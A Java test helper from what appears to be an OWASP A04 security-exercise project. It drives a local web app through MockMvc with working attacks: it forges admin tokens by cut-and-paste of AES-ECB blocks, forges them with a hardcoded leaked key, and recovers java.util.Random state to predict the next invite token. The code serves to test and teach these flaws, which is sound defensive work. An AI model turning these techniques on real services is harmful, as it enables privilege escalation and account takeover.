/*
 * The attacker's side of the A04 tests: HTTP helpers, ECB block surgery and the java.util.Random state recovery.
 * Author: Animesh Kumar Dubey
 */
package dev.animesh.secobs.owasp.a04.fixed;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;

import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.Base64;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import org.springframework.http.MediaType;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

final class Attacker {
    static final long MULT = 0x5DEECE66DL;
    static final long ADD = 0xBL;
    static final long MASK = (1L << 48) - 1;
    static final String PW = "a-long-test-password";

    private final MockMvc mvc;

    Attacker(MockMvc mvc) {
        this.mvc = mvc;
    }

    MvcResult post(String path, String json) throws Exception {
        return mvc.perform(org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post(path)
                .contentType(MediaType.APPLICATION_JSON).content(json)).andReturn();
    }

    String field(MvcResult r, String name) throws Exception {
        String body = r.getResponse().getContentAsString();
        return body.replaceAll(".*\"" + name + "\":\"([^\"]*)\".*", "$1");
    }

    MvcResult me(String token) throws Exception {
        return mvc.perform(get("/me").header("X-Profile", token)).andReturn();
    }

    byte[] profileFor(String jsonEmail) throws Exception {
        post("/register", "{\"email\":\"" + jsonEmail + "\",\"password\":\"" + PW + "\"}");
        return Base64.getUrlDecoder().decode(field(post("/login", "{\"email\":\"" + jsonEmail + "\",\"password\":\"" + PW + "\"}"), "profile"));
    }

    /** Blocks 0-1 of a token ending in "role=" plus block 1 of a token whose block 1 is "admin" + PKCS#7 padding. */
    String cutAndPaste() throws Exception {
        byte[] adminBlock = Arrays.copyOfRange(profileFor("AAAAAAAAAAadmin" + "\\u000b".repeat(11)), 16, 32);
        byte[] prefix = Arrays.copyOfRange(profileFor("mal@evil.test"), 0, 32);
        byte[] forged = Arrays.copyOf(prefix, 48);
        System.arraycopy(adminBlock, 0, forged, 32, 16);
        return Base64.getUrlEncoder().encodeToString(forged);
    }

    /** An admin token made with the key that ships in the vulnerable jar. */
    static String forgeWithLeakedKey() throws Exception {
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec("dev-only-key-16b".getBytes(StandardCharsets.US_ASCII), "AES"));
        return Base64.getUrlEncoder().encodeToString(c.doFinal("email=victim@shop.example&uid=1&role=admin".getBytes(StandardCharsets.UTF_8)));
    }

    /** java.util.Random keeps 48 bits and returns the top 32: try the 65,536 possible low bits. */
    static long recoverState(int o1, int o2) {
        for (long low = 0; low < 65536; low++) {
            long seed = ((o1 & 0xFFFFFFFFL) << 16) | low;
            long next = (seed * MULT + ADD) & MASK;
            if ((int) (next >>> 16) == o2) {
                return next;
            }
        }
        return -1;
    }

    /** Ask for one invite code; if it came from java.util.Random, return the next token it will produce. */
    String predictNextToken() throws Exception {
        String code = field(post("/invites", ""), "code");
        if (code.length() != 32) {
            return null;
        }
        int[] w = new int[4];
        for (int i = 0; i < 4; i++) {
            w[i] = (int) Long.parseLong(code.substring(8 * i, 8 * i + 8), 16);
        }
        long state = recoverState(w[0], w[1]);
        StringBuilder next = new StringBuilder();
        for (int i = 0; i < 6 && state >= 0; i++) {
            state = (state * MULT + ADD) & MASK;
            int out = (int) (state >>> 16);
            if (i >= 2) {
                next.append(String.format("%08x", out));
            } else if (out != w[i + 2]) {
                return null;
            }
        }
        return state < 0 ? null : next.toString();
    }
}
